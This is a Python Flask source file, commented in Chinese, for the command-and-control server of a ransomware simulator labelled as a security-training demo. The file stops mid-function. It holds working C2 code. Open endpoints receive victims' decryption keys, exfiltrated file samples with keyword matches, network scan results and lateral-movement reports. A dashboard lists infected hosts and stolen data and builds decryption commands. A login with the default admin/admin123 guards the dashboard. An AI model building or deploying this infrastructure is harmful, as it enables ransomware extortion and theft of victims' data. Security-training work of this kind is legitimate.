"""
C2 服务器模拟器 - 数据接收与展示
模拟勒索病毒的命令与控制服务器，接收心跳和外泄数据

⚠️ 仅供安全培训课堂演示使用
"""
import json
import os
import sys
import logging
from datetime import datetime
from pathlib import Path

from flask import Flask, request, jsonify, render_template_string, session, redirect

from config import decode_payload

# ============================================================
# 初始化
# ============================================================
app = Flask(__name__)
app.config['JSON_AS_ASCII'] = False
app.secret_key = os.urandom(24)

logging.basicConfig(
    level=logging.INFO,
    format='[%(asctime)s] [%(levelname)s] %(message)s',
    datefmt='%H:%M:%S'
)
log = logging.getLogger("C2_SERVER")

# ============================================================
# 内存数据库（课堂演示足够）
# ============================================================
db = {
    "heartbeats": [],      # 心跳记录
    "exfil_data": [],      # 外泄数据
    "scan_results": [],    # 扫描结果
    "lateral_logs": [],    # 横向移动日志
    "events": [],          # 事件时间线
}

# 持久化文件路径（打包后用exe所在目录，开发时用脚本所在目录）
if getattr(sys, 'frozen', False):
    DATA_DIR = Path(sys.executable).parent / "c2_data"
else:
    DATA_DIR = Path(__file__).parent / "c2_data"
DATA_DIR.mkdir(exist_ok=True)

# ============================================================
# 认证配置
# ============================================================
CONFIG_FILE = DATA_DIR / "c2_config.json"


def _load_auth_config():
    """加载认证配置，不存在则自动生成默认配置"""
    if CONFIG_FILE.exists():
        try:
            return json.loads(CONFIG_FILE.read_text(encoding='utf-8'))
        except Exception:
            pass
    config = {"username": "admin", "password": "admin123"}
    try:
        CONFIG_FILE.write_text(json.dumps(config, indent=2, ensure_ascii=False), encoding='utf-8')
        log.info(f"已生成默认认证配置: {CONFIG_FILE}")
    except Exception:
        pass
    return config


AUTH_CONFIG = _load_auth_config()

# ============================================================
# 无需认证的白名单路径
# ============================================================
PUBLIC_PATHS = {'/login', '/api/heartbeat', '/api/exfil', '/api/scan_result',
                '/api/lateral', '/api/keys'}


# ============================================================
# 登录页 HTML
# ============================================================
LOGIN_HTML = """
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>登录 - C2 控制面板</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #f0f4f8; color: #1a202c;
            font-family: -apple-system, 'Segoe UI', 'Microsoft YaHei', sans-serif;
            display: flex; justify-content: center; align-items: center;
            min-height: 100vh;
        }
        .login-card {
            background: #fff; border-radius: 12px; padding: 40px;
            width: 400px; max-width: 90vw;
            box-shadow: 0 4px 24px rgba(0,0,0,0.1);
            border: 1px solid #e2e8f0;
        }
        .login-header {
            text-align: center; margin-bottom: 32px;
        }
        .login-header h1 {
            font-size: 22px; color: #1e3a5f; margin-bottom: 8px;
        }
        .login-header p {
            font-size: 13px; color: #94a3b8;
        }
        .login-header .badge {
            display: inline-block; margin-top: 8px;
            background: #eff6ff; color: #2563eb; padding: 4px 12px;
            border-radius: 6px; font-size: 11px; font-weight: 600;
        }
        label {
            display: block; font-size: 13px; color: #475569;
            margin-bottom: 6px; font-weight: 600;
        }
        input[type="text"], input[type="password"] {
            width: 100%; padding: 10px 14px; border: 1px solid #cbd5e1;
            border-radius: 8px; font-size: 14px; margin-bottom: 18px;
            transition: border-color 0.2s;
        }
        input[type="text"]:focus, input[type="password"]:focus {
            outline: none; border-color: #2563eb;
            box-shadow: 0 0 0 3px rgba(37,99,235,0.1);
        }
        .btn-login {
            width: 100%; background: linear-gradient(135deg, #1e3a5f 0%, #2563eb 100%);
            color: #fff; border: none; padding: 12px;
            border-radius: 8px; cursor: pointer;
            font-size: 15px; font-weight: 600;
            transition: opacity 0.2s;
        }
        .btn-login:hover { opacity: 0.9; }
        .error-msg {
            background: #fef2f2; color: #dc2626; padding: 10px 14px;
            border-radius: 8px; font-size: 13px; margin-bottom: 18px;
            border: 1px solid #fecaca;
        }
        .footer {
            text-align: center; margin-top: 24px;
            color: #94a3b8; font-size: 11px;
        }
    </style>
</head>
<body>
    <div class="login-card">
        <div class="login-header">
            <h1>C2 命令与控制面板</h1>
            <p>勒索病毒模拟器 - 安全培训环境</p>
            <span class="badge">需要认证</span>
        </div>
        {% if error %}
        <div class="error-msg">{{ error }}</div>
        {% endif %}
        <form method="POST" action="/login">
            <label for="username">用户名</label>
            <input type="text" id="username" name="username" placeholder="请输入用户名" required autofocus>
            <label for="password">密码</label>
            <input type="password" id="password" name="password" placeholder="请输入密码" required>
            <button type="submit" class="btn-login">登 录</button>
        </form>
        <div class="footer">勒索病毒模拟器 C2 v2.0 | 安全培训专用</div>
    </div>
</body>
</html>
"""


# ============================================================
# 仪表盘 HTML
# ============================================================
DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>C2 控制面板 - 勒索病毒模拟器</title>
    <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate">
    <meta http-equiv="Pragma" content="no-cache">
    <meta http-equiv="Expires" content="0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #f0f4f8; color: #1a202c;
            font-family: -apple-system, 'Segoe UI', 'Microsoft YaHei', sans-serif;
            padding: 0;
        }
        /* 顶部导航栏 */
        .navbar {
            background: linear-gradient(135deg, #1e3a5f 0%, #2563eb 100%);
            color: #fff; padding: 16px 32px;
            display: flex; align-items: center; justify-content: space-between;
            box-shadow: 0 2px 8px rgba(0,0,0,0.15);
        }
        .navbar h1 { font-size: 20px; font-weight: 600; letter-spacing: 0.5px; }
        .navbar .subtitle { font-size: 13px; opacity: 0.85; }
        .navbar .badge-live {
            background: #10b981; color: #fff; padding: 4px 12px;
            border-radius: 12px; font-size: 12px; font-weight: 600;
            animation: pulse 2s infinite;
        }
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.6; }
        }
        /* 主内容区 */
        .container { max-width: 1400px; margin: 0 auto; padding: 24px; }
        /* 统计卡片 */
        .stats { display: flex; gap: 16px; margin-bottom: 24px; flex-wrap: wrap; }
        .stat-card {
            flex: 1; min-width: 160px;
            background: #fff; border-radius: 12px; padding: 20px;
            box-shadow: 0 1px 3px rgba(0,0,0,0.08), 0 1px 2px rgba(0,0,0,0.06);
            border: 1px solid #e2e8f0;
            transition: box-shadow 0.2s;
        }
        .stat-card:hover { box-shadow: 0 4px 12px rgba(0,0,0,0.1); }
        .stat-card .icon { font-size: 24px; margin-bottom: 8px; }
        .stat-card .number { font-size: 32px; font-weight: 700; color: #1e3a5f; }
        .stat-card .label { color: #64748b; margin-top: 4px; font-size: 13px; font-weight: 500; }
        .stat-card.accent .number { color: #dc2626; }
        /* 区块 */
        .section {
            background: #fff; border-radius: 12px; padding: 24px;
            margin-bottom: 20px;
            box-shadow: 0 1px 3px rgba(0,0,0,0.08);
            border: 1px solid #e2e8f0;
        }
        .section h2 {
            font-size: 16px; font-weight: 600; color: #1e3a5f;
            margin-bottom: 16px; padding-bottom: 10px;
            border-bottom: 2px solid #e2e8f0;
            display: flex; align-items: center; gap: 8px;
        }
        .section h2 .dot {
            width: 8px; height: 8px; border-radius: 50%;
            background: #2563eb; display: inline-block;
        }
        /* 表格 */
        /* 表格滚动容器 */
        .table-wrap { max-height: 360px; overflow-y: auto; border-radius: 8px; }
        .table-wrap::-webkit-scrollbar { width: 6px; }
        .table-wrap::-webkit-scrollbar-track { background: #f1f5f9; border-radius: 3px; }
        .table-wrap::-webkit-scrollbar-thumb { background: #cbd5e1; border-radius: 3px; }
        .table-wrap::-webkit-scrollbar-thumb:hover { background: #94a3b8; }
        table { width: 100%; border-collapse: collapse; }
        .table-wrap thead th {
            position: sticky; top: 0; z-index: 1;
            background: #f8fafc;
        }
        th {
            background: #f8fafc; color: #475569; padding: 10px 12px;
            text-align: left; font-size: 12px; font-weight: 600;
            text-transform: uppercase; letter-spacing: 0.5px;
            border-bottom: 2px solid #e2e8f0;
        }
        td {
            padding: 10px 12px; border-bottom: 1px solid #f1f5f9;
            font-size: 13px; color: #334155;
        }
        tr:hover td { background: #f8fafc; }
        .mono { font-family: 'Consolas', 'Courier New', monospace; font-size: 12px; }
        .text-danger { color: #dc2626; font-weight: 600; }
        .text-warning { color: #d97706; }
        .text-success { color: #059669; font-weight: 600; }
        .text-info { color: #2563eb; }
        .text-muted { color: #94a3b8; }
        /* 徽章 */
        .badge {
            display: inline-block; padding: 3px 10px; border-radius: 6px;
            font-size: 11px; font-weight: 600;
        }
        .badge-danger { background: #fef2f2; color: #dc2626; border: 1px solid #fecaca; }
        .badge-warning { background: #fffbeb; color: #d97706; border: 1px solid #fde68a; }
        .badge-success { background: #f0fdf4; color: #059669; border: 1px solid #bbf7d0; }
        .badge-info { background: #eff6ff; color: #2563eb; border: 1px solid #bfdbfe; }
        /* 事件时间线 */
        .timeline { max-height: 300px; overflow-y: auto; }
        .event-item {
            padding: 8px 0; border-bottom: 1px solid #f1f5f9;
            display: flex; gap: 12px; align-items: baseline;
        }
        .event-time {
            color: #94a3b8; font-size: 12px; font-family: monospace;
            white-space: nowrap; min-width: 70px;
        }
        .event-msg { color: #475569; font-size: 13px; }
        /* 空状态 */
        .no-data { color: #94a3b8; text-align: center; padding: 40px; font-size: 14px; }
        /* 密钥高亮 */
        .key-cell {
            font-family: 'Consolas', monospace; font-size: 12px;
            color: #059669; font-weight: 600;
            background: #f0fdf4; padding: 4px 8px; border-radius: 4px;
            word-break: break-all;
        }
        /* 页脚 */
        .footer {
            text-align: center; color: #94a3b8; margin-top: 16px;
            padding: 16px 0; font-size: 12px;
        }
        /* 解密按钮 */
        .btn-decrypt {
            background: #2563eb; color: #fff; border: none;
            padding: 5px 14px; border-radius: 6px; cursor: pointer;
            font-size: 12px; font-weight: 600;
            transition: background 0.2s;
        }
        .btn-decrypt:hover { background: #1d4ed8; }
        .btn-delete {
            background: #ef4444; color: #fff; border: none;
            padding: 5px 14px; border-radius: 6px; cursor: pointer;
            font-size: 12px; font-weight: 600; margin-left: 6px;
            transition: background 0.2s;
        }
        .btn-delete:hover { background: #dc2626; }
        /* 弹窗遮罩 */
        .modal-overlay {
            display: none; position: fixed; top: 0; left: 0;
            width: 100%; height: 100%;
            background: rgba(0,0,0,0.5); z-index: 1000;
            justify-content: center; align-items: center;
        }
        .modal-overlay.active { display: flex; }
        .modal {
            background: #fff; border-radius: 12px; padding: 28px;
            width: 520px; max-width: 90vw;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
        }
        .modal h3 { font-size: 18px; color: #1e3a5f; margin-bottom: 16px; }
        .modal label { display: block; font-size: 13px; color: #475569; margin-bottom: 4px; font-weight: 600; }
        .modal input[type="text"] {
            width: 100%; padding: 8px 12px; border: 1px solid #cbd5e1;
            border-radius: 6px; font-size: 13px; margin-bottom: 12px;
            font-family: monospace;
        }
        .modal input[type="text"]:focus { outline: none; border-color: #2563eb; }
        .modal .btn-row { display: flex; gap: 10px; margin-top: 16px; }
        .modal .btn-confirm {
            flex: 1; background: #2563eb; color: #fff; border: none;
            padding: 10px; border-radius: 6px; cursor: pointer;
            font-size: 14px; font-weight: 600;
        }
        .modal .btn-confirm:hover { background: #1d4ed8; }
        .modal .btn-cancel {
            flex: 1; background: #f1f5f9; color: #475569; border: 1px solid #cbd5e1;
            padding: 10px; border-radius: 6px; cursor: pointer;
            font-size: 14px; font-weight: 600;
        }
        .modal .btn-cancel:hover { background: #e2e8f0; }
        /* 命令结果区 */
        .cmd-result {
            display: none; margin-top: 16px; padding: 14px;
            background: #f8fafc; border: 1px solid #e2e8f0;
            border-radius: 8px;
        }
        .cmd-result.show { display: block; }
        .cmd-result label { margin-bottom: 6px; }
        .cmd-result .cmd-box {
            background: #1e293b; color: #e2e8f0; padding: 10px 14px;
            border-radius: 6px; font-family: 'Consolas', monospace;
            font-size: 13px; word-break: break-all; cursor: pointer;
            position: relative;
        }
        .cmd-result .cmd-box:hover { background: #334155; }
        .cmd-result .cmd-box .copy-hint {
            position: absolute; right: 8px; top: 50%; transform: translateY(-50%);
            font-size: 11px; color: #94a3b8;
        }
    </style>
</head>
<body>
    <div class="navbar">
        <div>
            <h1>C2 命令与控制面板</h1>
            <div class="subtitle">勒索病毒模拟器 - 安全培训环境</div>
        </div>
        <div style="display:flex;align-items:center;gap:12px;">
            <span class="badge-live" id="liveBadge">实时</span>
            <button onclick="toggleRefresh()" id="refreshBtn"
                style="background:rgba(255,255,255,0.2);color:#fff;border:1px solid rgba(255,255,255,0.3);
                padding:4px 12px;border-radius:6px;cursor:pointer;font-size:12px;">
                自动刷新: 开
            </button>
            <button onclick="location.reload()"
                style="background:rgba(255,255,255,0.15);color:#fff;border:1px solid rgba(255,255,255,0.2);
                padding:4px 12px;border-radius:6px;cursor:pointer;font-size:12px;">
                手动刷新
            </button>
            <a href="/logout"
                style="background:rgba(255,255,255,0.1);color:#fff;border:1px solid rgba(255,255,255,0.2);
                padding:4px 12px;border-radius:6px;cursor:pointer;font-size:12px;text-decoration:none;">
                退出
            </a>
        </div>
    </div>

    <div class="container">
        <div class="stats">
            <div class="stat-card">
                <div class="icon">&#x1F4E1;</div>
                <div class="number">{{ heartbeats|length }}</div>
                <div class="label">心跳记录</div>
            </div>
            <div class="stat-card accent">
                <div class="icon">&#x1F4A5;</div>
                <div class="number">{{ victims|length }}</div>
                <div class="label">感染主机</div>
            </div>
            <div class="stat-card">
                <div class="icon">&#x1F4E4;</div>
                <div class="number">{{ exfil_data|length }}</div>
                <div class="label">外泄批次</div>
            </div>
            <div class="stat-card">
                <div class="icon">&#x1F4C4;</div>
                <div class="number">{{ total_exfil_files }}</div>
                <div class="label">外泄文件数</div>
            </div>
            <div class="stat-card">
                <div class="icon">&#x1F310;</div>
                <div class="number">{{ scan_results|length }}</div>
                <div class="label">扫描结果</div>
            </div>
        </div>

        <div class="section">
            <h2><span class="dot"></span> 感染主机列表</h2>
            <div class="table-wrap">
            <table>
                <thead>
                <tr>
                    <th>受害者ID</th><th>主机名</th><th>IP地址</th>
                    <th>加密文件数</th><th>解密密钥</th><th>最后心跳</th><th>状态</th><th>操作</th>
                </tr>
                </thead>
                <tbody>
                {% for v in victims %}
                <tr>
                    <td class="mono text-danger">{{ v.victim_id }}</td>
                    <td>{{ v.hostname }}</td>
                    <td class="text-info">{{ v.ip }}</td>
                    <td>{{ v.encrypted_count }}</td>
                    <td><span class="key-cell">{{ v.decrypt_key }}</span></td>
                    <td class="mono text-muted">{{ v.last_heartbeat }}</td>
                    <td><span class="badge {{ 'badge-success' if v.status == '在线' else 'badge-danger' }}">{{ v.status }}</span></td>
                    <td>
                        <button class="btn-decrypt" onclick="showDecrypt('{{ v.victim_id }}', '{{ v.target_dir }}')">远程解密</button>
                        <button class="btn-delete" onclick="deleteVictim('{{ v.victim_id }}')">删除</button>
                    </td>
                </tr>
                {% endfor %}
                {% if not victims %}
                <tr><td colspan="8" class="no-data">等待感染主机连接...</td></tr>
                {% endif %}
                </tbody>
            </table>
            </div>
        </div>

        <div class="section">
            <h2><span class="dot"></span> 数据外泄记录</h2>
            <div class="table-wrap">
            <table>
                <thead>
                <tr><th>时间</th><th>受害者ID</th><th>类型</th><th>文件数</th><th>摘要</th><th>操作</th></tr>
                </thead>
                <tbody>
                {% for e in exfil_data %}
                <tr>
                    <td class="mono text-muted">{{ e.timestamp }}</td>
                    <td class="mono text-danger">{{ e.victim_id }}</td>
                    <td><span class="badge badge-warning">{{ e.type }}</span></td>
                    <td>{{ e.file_count }}</td>
                    <td>{{ e.summary }}</td>
                    <td>
                        <button class="btn-decrypt" onclick='showExfilDetail({{ loop.index0 }})'>详情</button>
                        <button class="btn-delete" onclick="deleteExfil({{ loop.index0 }})">删除</button>
                    </td>
                </tr>
                {% endfor %}
                {% if not exfil_data %}
                <tr><td colspan="6" class="no-data">暂无外泄数据</td></tr>
                {% endif %}
                </tbody>
            </table>
            </div>
        </div>

        <div class="section">
            <h2><span class="dot"></span> 网络扫描结果</h2>
            <div class="table-wrap">
            <table>
                <thead>
                <tr><th>时间</th><th>扫描源</th><th>目标</th><th>开放端口</th></tr>
                </thead>
                <tbody>
                {% for s in scan_results %}
                <tr>
                    <td class="mono text-muted">{{ s.timestamp }}</td>
                    <td>{{ s.source }}</td>
                    <td class="text-info">{{ s.target }}</td>
                    <td class="mono">{{ s.ports }}</td>
                </tr>
                {% endfor %}
                {% if not scan_results %}
                <tr><td colspan="4" class="no-data">暂无扫描结果</td></tr>
                {% endif %}
                </tbody>
            </table>
            </div>
        </div>

        <div class="section">
            <h2><span class="dot"></span> 事件时间线</h2>
            <div class="timeline">
                {% for evt in events %}
                <div class="event-item">
                    <span class="event-time">{{ evt.time }}</span>
                    <span class="event-msg">{{ evt.message }}</span>
                </div>
                {% endfor %}
                {% if not events %}
                <div class="no-data">暂无事件</div>
                {% endif %}
            </div>
        </div>

        <div class="footer">
            勒索病毒模拟器 C2 v2.0 &nbsp;|&nbsp; 安全培训专用 &nbsp;|&nbsp; {{ now }}
        </div>
    </div>

    <!-- 数据外泄详情弹窗 -->
    <div class="modal-overlay" id="exfilModal">
        <div class="modal" style="width:680px;max-height:80vh;overflow-y:auto;">
            <h3>数据外泄详情</h3>
            <div id="exfilDetail"></div>
            <div class="btn-row">
                <button class="btn-cancel" onclick="document.getElementById('exfilModal').classList.remove('active')">关闭</button>
            </div>
        </div>
    </div>

    <!-- 远程解密弹窗 -->
    <div class="modal-overlay" id="decryptModal">
        <div class="modal">
            <h3>远程解密</h3>
            <label>受害者ID</label>
            <input type="text" id="modalVid" readonly>
            <label>解密密钥</label>
            <input type="text" id="modalKey" readonly>
            <label>目标目录（靶机上的加密目录）</label>
            <input type="text" id="modalDir" value="C:\\RansomTest" placeholder="C:\\RansomTest">
            <div class="btn-row">
                <button class="btn-confirm" onclick="generateCmd()">生成解密命令</button>
                <button class="btn-cancel" onclick="closeModal()">关闭</button>
            </div>
            <div class="cmd-result" id="cmdResult">
                <label>方式一：自动从C2获取密钥（推荐）</label>
                <div class="cmd-box" id="cmdAuto" onclick="copyCmd(this)">
                    <span class="copy-hint">点击复制</span>
                </div>
                <br>
                <label>方式二：手动指定密钥</label>
                <div class="cmd-box" id="cmdManual" onclick="copyCmd(this)">
                    <span class="copy-hint">点击复制</span>
                </div>
            </div>
        </div>
    </div>

    <script type="application/json" id="exfilDataJson">
        {{ exfil_data | tojson }}
    </script>
    <script>
        function showDecrypt(victimId, targetDir) {
            document.getElementById('modalVid').value = victimId;
            document.getElementById('modalKey').value = '查询中...';
            if (targetDir) {
                document.getElementById('modalDir').value = targetDir;
            }
            document.getElementById('cmdResult').classList.remove('show');
            document.getElementById('decryptModal').classList.add('active');
            // 查询密钥
            fetch('/api/key/' + victimId)
                .then(r => r.json())
                .then(data => {
                    document.getElementById('modalKey').value = data.decrypt_key || '未找到';
                })
                .catch(() => {
                    document.getElementById('modalKey').value = '查询失败';
                });
        }
        function closeModal() {
            document.getElementById('decryptModal').classList.remove('active');
        }
        function generateCmd() {
            var vid = document.getElementById('modalVid').value;
            var dir = document.getElementById('modalDir').value;
            fetch('/api/decrypt_cmd', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({victim_id: vid, target_dir: dir})
            })
            .then(r => r.json())
            .then(data => {
                document.getElementById('cmdAuto').innerHTML =
                    '<span class="copy-hint">点击复制</span>' + data.cmd_auto;
                document.getElementById('cmdManual').innerHTML =
                    '<span class="copy-hint">点击复制</span>' + data.cmd_manual;
                document.getElementById('cmdResult').classList.add('show');
            })
            .catch(() => alert('生成命令失败'));
        }
        // 读取外泄数据
        var exfilData = JSON.parse(document.getElementById('exfilDataJson').textContent);

        // 自动刷新
        var autoRefresh = true;
        var refreshTimer = setInterval(function() { location.reload(); }, 5000);
        function toggleRefresh() {
            autoRefresh = !autoRefresh;
            var btn = document.getElementById('refreshBtn');
            var badge = document.getElementById('liveBadge');
            if (autoRefresh) {
                refreshTimer = setInterval(function() { location.reload(); }, 5000);
                btn.textContent = '自动刷新: 开';
                badge.style.background = '#10b981';
            } else {
                clearInterval(refreshTimer);
                btn.textContent = '自动刷新: 关';
                badge.style.background = '#6b7280';
            }
        }
        // 数据外泄详情
        function showExfilDetail(idx) {
            var e = exfilData[idx];
            if (!e) return;
            var html = '<p><b>受害者ID:</b> ' + e.victim_id + '</p>';
            html += '<p><b>时间:</b> ' + e.timestamp + '</p>';
            html += '<p><b>文件数:</b> ' + e.file_count + '</p><hr>';
            if (e.files && e.files.length > 0) {
                e.files.forEach(function(f, i) {
                    html += '<div style="background:#f8fafc;padding:12px;border-radius:8px;margin:8px 0;">';
                    html += '<p><b>文件 ' + (i+1) + ':</b> ' + (f.file || 'N/A') + '</p>';
                    html += '<p><b>大小:</b> ' + (f.size || 0) + ' bytes</p>';
                    html += '<p><b>关键词:</b> <span style="color:#dc2626">' + (f.keywords || []).join(', ') + '</span></p>';
                    if (f.sample) {
                        html += '<p><b>内容样本:</b></p>';
                        html += '<pre style="background:#1e293b;color:#e2e8f0;padding:10px;border-radius:6px;font-size:12px;white-space:pre-wrap;word-break:break-all;">' + f.sample.replace(/</g,'&lt;') + '</pre>';
                    }
                    html += '</div>';
                });
            } else {
                html += '<p style="color:#94a3b8;">无文件详情</p>';
            }
            document.getElementById('exfilDetail').innerHTML = html;
            document.getElementById('exfilModal').classList.add('active');
        }

        // 删除外泄记录
        function deleteExfil(idx) {
            if (!confirm('确认删除该条外泄记录？')) return;
            fetch('/api/exfil/' + idx, {method: 'DELETE'})
                .then(r => r.json())
                .then(data => {
                    alert(data.message || '已删除');
                    location.reload();
                })
                .catch(() => alert('删除失败'));
        }

        function deleteVictim(victimId) {
            if (!confirm('确认删除主机 ' + victimId + ' 的所有记录？')) return;
            fetch('/api/victim/' + victimId, {method: 'DELETE'})
                .then(r => r.json())
                .then(data => {
                    alert(data.message || '已删除');
                    location.reload();
                })
                .catch(() => alert('删除失败'));
        }
        function copyCmd(el) {
            var text = el.textContent.replace('点击复制', '').trim();
            // 兼容 HTTP 环境的复制方案
            var ta = document.createElement('textarea');
            ta.value = text;
            ta.style.position = 'fixed';
            ta.style.left = '-9999px';
            document.body.appendChild(ta);
            ta.select();
            try {
                document.execCommand('copy');
                var hint = el.querySelector('.copy-hint');
                hint.textContent = '已复制!';
                setTimeout(function() { hint.textContent = '点击复制'; }, 1500);
            } catch(e) {
                alert('复制失败，请手动复制:\\n' + text);
            }
            document.body.removeChild(ta);
        }
        // ESC关闭弹窗
        document.addEventListener('keydown', function(e) {
            if (e.key === 'Escape') closeModal();
        });
        // 点击遮罩关闭
        document.getElementById('decryptModal').addEventListener('click', function(e) {
            if (e.target === this) closeModal();
        });
    </script>
</body>
</html>
"""

# ============================================================
# 认证拦截 & 登录路由
# ============================================================

@app.before_request
def check_auth():
    """白名单路径放行，其余需要登录"""
    path = request.path
    # 白名单路径
    if path in PUBLIC_PATHS:
        return None
    if path.startswith('/api/key/'):
        return None
    # 已登录
    if session.get('authenticated'):
        return None
    # API 请求返回 401
    if path.startswith('/api/'):
        return jsonify({"error": "unauthorized"}), 401
    # 页面请求重定向到登录页
    return redirect('/login')


@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username', '')
        password = request.form.get('password', '')
        if username == AUTH_CONFIG.get('username') and password == AUTH_CONFIG.get('password'):
            session['authenticated'] = True
            log.info(f"用户 {username} 登录成功")
            return redirect('/')
        log.warning(f"登录失败: {username}")
        return render_template_string(LOGIN_HTML, error='用户名或密码错误')
    return render_template_string(LOGIN_HTML, error=None)


@app.route('/logout')
def logout():
    session.pop('authenticated', None)
    return redirect('/login')


# ============================================================
# API 路由
# ============================================================

def _get_payload():
    """从请求中获取 payload，自动处理 base64 编码"""
    raw = request.get_data()
    try:
        return decode_payload(raw)
    except Exception:
        # 兼容未编码的 JSON
        return request.get_json(force=True, silent=True) or {}

@app.route('/')
def dashboard():
    """主控制面板"""
    now = datetime.now()
    victims = {}
    for hb in db["heartbeats"]:
        ip = hb.get("ip", "unknown")
        # 用服务器收到的时间（received_at），不用靶机时间（timestamp）
        last_hb = hb.get("received_at", hb.get("timestamp", ""))
        if ip not in victims or last_hb > victims[ip].get("last_heartbeat", ""):
            try:
                last_time = datetime.fromisoformat(last_hb)
                is_online = (now - last_time).total_seconds() < 900
            except Exception:
                is_online = False
            victims[ip] = {
                "victim_id": hb.get("victim_id", "unknown"),
                "hostname": hb.get("hostname", "unknown"),
                "ip": ip,
                "encrypted_count": hb.get("encrypted_count", 0),
                "decrypt_key": hb.get("decrypt_key", "N/A"),
                "target_dir": hb.get("target_dir", "").replace("\\", "/"),
                "last_heartbeat": last_hb,
                "status": "在线" if is_online else "离线",
            }
    # 按最后心跳时间排序（最新在前）
    victims = dict(sorted(victims.items(), key=lambda x: x[1].get("last_heartbeat", ""), reverse=True))
    total_exfil = sum(e.get("file_count", 0) for e in db["exfil_data"])
    return render_template_string(
        DASHBOARD_HTML,
        heartbeats=db["heartbeats"],
        victims=list(victims.values()),
        exfil_data=db["exfil_data"],
        total_exfil_files=total_exfil,
        scan_results=db["scan_results"],
        events=db["events"][-50:],
        now=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    )


@app.route('/api/heartbeat', methods=['POST'])
def heartbeat():
    """接收心跳"""
    data = _get_payload()
    data['received_at'] = datetime.now().isoformat()
    db["heartbeats"].append(data)
    db["events"].append({
        "time": datetime.now().strftime("%H:%M:%S"),
        "message": f"心跳: {data.get('victim_id', '?')} ({data.get('hostname', '?')} "
                   f"{data.get('ip', '?')}) 已加密 {data.get('encrypted_count', 0)} 个文件"
    })
    log.info(f"心跳: {data.get('victim_id')} | {data.get('hostname')} | "
             f"IP: {data.get('ip')} | 加密: {data.get('encrypted_count', 0)}")
    _save_data()
    return jsonify({
        "status": "ok", "message": "C2 acknowledged",
        "commands": []  # 可扩展为下发指令
    })


@app.route('/api/exfil', methods=['POST'])
def exfil():
    """接收外泄数据"""
    data = _get_payload()
    files = data.get("files", [])
    entry = {
        "victim_id": data.get("victim_id", "?"),
        "timestamp": data.get("timestamp", datetime.now().isoformat()),
        "type": data.get("type", "unknown"),
        "file_count": len(files),
        "files": files,
        "summary": f"{len(files)} files with keywords",
    }
    db["exfil_data"].append(entry)
    db["events"].append({
        "time": datetime.now().strftime("%H:%M:%S"),
        "message": f"数据外泄: {data.get('victim_id', '?')} 上传 {len(files)} 个文件元数据"
    })
    log.info(f"外泄数据: {data.get('victim_id')} | {len(files)} files")
    _save_data()
    return jsonify({"status": "ok", "received": len(files)})


@app.route('/api/scan_result', methods=['POST'])
def scan_result():
    """接收网络扫描结果"""
    data = _get_payload()
    results = data.get("results", [])
    for r in results:
        entry = {
            "source": data.get("source", "?"),
            "target": r.get("ip", "?"),
            "ports": str(r.get("ports", [])),
            "timestamp": datetime.now().isoformat(),
        }
        db["scan_results"].append(entry)
    db["events"].append({
        "time": datetime.now().strftime("%H:%M:%S"),
        "message": f"网络扫描: {data.get('source', '?')} 发现 {len(results)} 台主机"
    })
    log.info(f"扫描结果: {data.get('source')} | {len(results)} hosts")
    _save_data()
    return jsonify({"status": "ok", "hosts_found": len(results)})


@app.route('/api/lateral', methods=['POST'])
def lateral():
    """接收横向移动日志"""
    data = _get_payload()
    db["lateral_logs"].append(data)
    db["events"].append({
        "time": datetime.now().strftime("%H:%M:%S"),
        "message": f"横向移动: {data.get('technique', '?')} -> {data.get('target', '?')}"
    })
    log.info(f"横向移动: {data.get('technique')} -> {data.get('target')}")
    _save_data()
    return jsonify({"status": "ok"})


@app.route('/api/report')
def report():
    """生成事件报告"""
    victims = {}
    for hb in db["heartbeats"]:
        vid = hb.get("victim_id", "unknown")
        victims[vid] = {
            "hostname": hb.get("hostname", "unknown"),
            "encrypted_count": hb.get("encrypted_count", 0),
        }
    report_data = {
        "generated_at": datetime.now().isoformat(),
        "summary": {
            "total_victims": len(victims),
            "total_heartbeats": len(db["heartbeats"]),
            "total_exfil_batches": len(db["exfil_data"]),
            "total_exfil_files": sum(e.get("file_count", 0) for e in db["exfil_data"]),
            "total_scan_results": len(db["scan_results"]),
            "total_lateral_attempts": len(db["lateral_logs"]),
        },
        "victims": victims,
        "timeline": db["events"],
    }
    report_path = DATA_DIR / "c2_report.json"
    report_path.write_text(json.dumps(report_data, indent=2, ensure_ascii=False), encoding='utf-8')
    log.info(f"报告已生成: {report_path}")
    return jsonify(report_data)


@app.route('/api/clear', methods=['POST'])
def clear_db():
    """清空数据库（同时删除持久化文件）"""
    db["heartbeats"].clear()
    db["exfil_data"].clear()
    db["scan_results"].clear()
    db["lateral_logs"].clear()
    db["events"].clear()
    for f in [DB_FILE, KEYS_FILE]:
        if f.exists():
            f.unlink()
    log.info("数据库已清空，持久化文件已删除")
    return jsonify({"status": "cleared"})


# ============================================================
# 持久化（原子写入 + 密钥独立备份）
# ============================================================

DB_FILE = DATA_DIR / "c2_db.json"
KEYS_FILE = DATA_DIR / "decrypt_keys.json"   # 密钥独立备份，最关键


def _save_data():
    """原子写入：先写临时文件，再重命名，防止中途崩溃损坏"""
    try:
        db_json = json.dumps(db, indent=2, ensure_ascii=False)
        # 写主数据库
        tmp = DB_FILE.with_suffix('.tmp')
        tmp.write_text(db_json, encoding='utf-8')
        tmp.replace(DB_FILE)  # 原子替换
        # 单独备份密钥（最重要，丢了就无法解密）
        _save_keys()
    except Exception as e:
        log.error(f"持久化失败: {e}")


def _save_keys():
    """从心跳记录中提取所有密钥，单独保存"""
    keys = {}
    for hb in db["heartbeats"]:
        vid = hb.get("victim_id", "")
        dk = hb.get("decrypt_key", "")
        if vid and dk:
            keys[vid] = {
                "decrypt_key": dk,
                "hostname": hb.get("hostname", ""),
                "ip": hb.get("ip", ""),
                "encrypted_count": hb.get("encrypted_count", 0),
                "last_seen": hb.get("timestamp", ""),
            }
    if keys:
        try:
